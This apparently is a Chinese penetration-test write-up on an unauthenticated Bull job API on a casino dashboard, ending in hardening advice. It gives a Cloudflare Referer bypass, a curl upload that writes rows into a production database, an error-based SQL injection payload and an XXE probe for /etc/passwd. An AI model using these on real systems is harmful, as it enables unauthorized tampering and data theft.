# Bull 调度 API 零鉴权 xlsx 上传 → LoadDygGame worker → 生产 casino_games 落行

## 一、漏洞形态

生产调度子域 `dashboard.<主域>` 同时挂两套入口：

| 入口 | 鉴权 | 能力 |
|---|---|---|
| `/dashboard/**`（Bull Board UI + 原生队列 API） | HTTP Basic | 队列查看/重放/清空/加 job |
| `/api/v1/job/<action>`（自研 job 调度 API） | **无** | 直接向指定队列注入 job |

关键点：这条自研路由**不是"读"而带副作用**，而且接收 multipart 文件。

- 路由：`POST /api/v1/job/add-dyg-games-job`
- 参数：`multipart/form-data`，唯一字段 `file`（xlsx 字节流）
- 去向：`LoadGame-Queue`，job name `LoadDygGame`
- worker：SheetJS/xlsx 解析工作簿 → 逐行映射 → Sequelize `casino_games` 插入

列名映射（**表头必须原样**）：

| xlsx 表头 | 落库字段 |
|---|---|
| `SN` | 行序号/忽略 |
| `ID` | `casino_game_id`（唯一键，重复会失败） |
| `Game Title (English)` | `name` |
| `Game Type` | 游戏类型枚举（空/非法 → `Invalid game type`） |
| `Game Icon Url` | `thumbnail_url`（原样存储，**服务端不抓取**） |

`casino_provider_id` / `casino_category_id` 由 worker 侧默认值或 provider 推导；新增行 `is_active` 默认 false。

## 二、前置条件

1. 能访问 `dashboard.<主域>`。前置 Cloudflare 时，访问规则只校验 **Referer 是否包含主域子串**，
   带 `Referer: https://<主域>/`（或 `https://evil.com/<主域>`）+ 浏览器 UA 即可到源站。
2. **不需要** Authorization / Cookie / Basic / 任何账号。
3. 一个结构正确的 xlsx（不是 csv，不是纯文本 —— 见失败原因 4/5）。

## 三、复现步骤

### 1. 生成最小 xlsx

```python
import openpyxl
wb = openpyxl.Workbook(); ws = wb.active
ws.append(["SN", "ID", "Game Title (English)", "Game Type", "Game Icon Url"])
ws.append(["1", "999994", "Probe Game", "slot", "https://assets.example.com/probe.png"])
wb.save("t1.xlsx")
```

无 openpyxl 时手写 zip（`[Content_Types].xml` / `_rels/.rels` / `xl/workbook.xml` /
`xl/_rels/workbook.xml.rels` / `xl/worksheets/sheet1.xml` / `xl/sharedStrings.xml`）同样被接受 —— 它就是标准 OOXML。

要点：`ID` 必须是**当前表里不存在的** casino_game_id，否则唯一约束报错（见失败原因 3）。

### 2. 零凭据投递

```
POST /api/v1/job/add-dyg-games-job HTTP/1.1
Host: dashboard.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36
Referer: https://<主域>/
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="file"; filename="t1.xlsx"
Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet

<最小 xlsx 字节流>
------x--
```

```bash
curl -sk --noproxy '*' -X POST 'https://dashboard.<主域>/api/v1/job/add-dyg-games-job' \
  -H "User-Agent: $UA" -H 'Referer: https://<主域>/' \
  -F 'file=@t1.xlsx;type=application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'
```

期望 `HTTP 200`。**注意：200 只代表 job 入队，不代表落库。**

### 3. 确认 worker 真实消费

面板读接口需要 Basic（注入不需要），只用来做观察：

```
GET /dashboard/api/queues?activeQueue=LoadGame-Queue&status=latest&page=1&jobsPerPage=5
Authorization: Basic <REDACTED>

GET /dashboard/api/queues/LoadGame-Queue/<jobId>
Authorization: Basic <REDACTED>
```

成功形态：

```json
{"job":{"id":"57","isFailed":false,
  "returnValue":"{\"totalRows\":1,\"insertedRows\":1,\"updatedRows\":0,\"failedRows\":0,\"errors\":[]}",
  "data":{"file":{"file":{"originalname":"t4_xxe.xlsx", "...":"..."}}},
  "processedOn":..., "finishedOn":...}}
```

`processedOn` / `finishedOn` 非空 → 被真实 worker 消费；`insertedRows=1` → 已进 DB。

### 4. 独立回读（证明不是回显）

复用同站点 `DownloadReportJob` 的 `orderBy` 报错型只读 SQLi（见条目
`bull-downloadreport-orderby-raw-sqli-error-bas`）把整行 JSON 顶出来：

```
POST /api/v1/job/add-download-reports-job
Content-Type: application/json

{"reportName":"getBankingTransaction",
 "filters":{"startDate":"2026-10-30","endDate":"2026-11-06",
            "orderBy":"(select cast((select to_jsonb(t)::text from casino_games t where casino_game_id::text='999994') as int))"},
 "adminEmail":"probe@example.com","adminId":1,"adminUserName":"x"}
```

该 job 的 `failedReason` 会带上被强转失败的整行文本：

```json
"invalid input syntax for type integer: "{\"id\": 133046, \"name\": \"Probe Game\",
 \"casino_game_id\": \"999994\", \"thumbnail_url\": \"https://assets.example.com/probe.png\",
 \"casino_provider_id\": 1677, \"casino_category_id\": 29, \"is_active\": false, ...}"
```

字段与上传 xlsx 一一对应 → 落库确证。替代回读面：后台游戏管理列表、前台游戏目录接口。

## 四、判据

四条同时满足才算成立：

1. 不带任何认证头 POST `add-dyg-games-job` → 200；
2. `LoadGame-Queue` 出现对应 job，`data.file.file.originalname` 为上传的文件名；
3. 该 job `isFailed=false`、`processedOn/finishedOn` 非空、`returnValue.insertedRows>=1`；
4. 独立只读通道/后台列表能读到该 `casino_game_id` 行，且 `name` / `thumbnail_url` 值与 xlsx 一致。

只有 1、2 说明只是入队，不能算写入成功。

## 五、失败时的常见原因（实测踩过）

1. **403 + 约 5.6KB**：Cloudflare 拦截页。Referer 必须是含主域子串的完整 URL，并配浏览器 UA。
2. **401 / 404 / 405**：不同环境 action 开放程度不同（同站 `add-load-games-job` 在未鉴权路径上返回 401，
   只有部分 action 全开）。先枚举 `/api/v1/job/*`，再从返回 200 的那个进。
3. **`isFailed=true` + `failedReason="Validation error"`，且已到插入阶段**：
   最常见是 `casino_game_id` 与既有行重复（唯一约束）。换一个新 ID 重投即可 ——
   这条错误本身也证明"零鉴权 job 确实走到了 DB 写"。
4. **`failedReason="Invalid game type"`**：文件被当 **CSV** 解析而非 zip/xlsx（纯文本、扩展名或
   Content-Type 被判成 csv），或 `Game Type` 值不在枚举里。必须给标准 OOXML 字节流 + 合法类型值。
5. **`insertedRows=0` / `totalRows=0`**：表头名不精确（`Game Title (English)` 带括号与空格，
   大小写、空格都要一致），或数据不在第一个 sheet。
6. **文件被拒但无明确错误**：检查 multipart 字段名必须是 `file`，filename 保留 `.xlsx` 后缀。
7. **200 但队列里没有 job**：多实例/多 Redis 环境看到的是不同队列；用 `?activeQueue=LoadGame-Queue`
   逐个队列翻最近 job。

## 六、边界（别写成超出的结论）

- **XXE 阴性**：在 `sharedStrings.xml` 里放 `<!ENTITY xxe SYSTEM "file:///etc/passwd">`，
  落库值只有字面量 `&xxe;`，不含 `/etc/passwd` 内容 → 该解析器不展开外部实体。
- **SSRF 未取得**：`Game Icon Url` 被原样写进 `thumbnail_url`，未观察到服务端回源抓取。
- 影响面是**生产数据完整性**（可注入/覆盖游戏记录、名称、图标 URL、上下架），不是资金面；
  不能据此声称打到出款/提现链路。
- 授权测试收尾应把注入行恢复（`is_active`、原记录），避免污染生产目录。

## 七、加固建议

- `/api/v1/job/*` 必须复用 `dashboard/**` 的鉴权中间件，不能靠 Cloudflare Referer 规则当唯一门禁；
- 上传导入类 job 加服务端列白名单 / 行数上限 / 目标表字段白名单，禁止客户端直控唯一键与上下架；
- worker 侧对文件做 magic bytes + 结构校验，解析库关闭实体与外部资源；
- job 调度 API 与面板分域或加 mTLS/内网 ACL，记录完整审计日志（来源 IP、上传文件哈希、变更行）。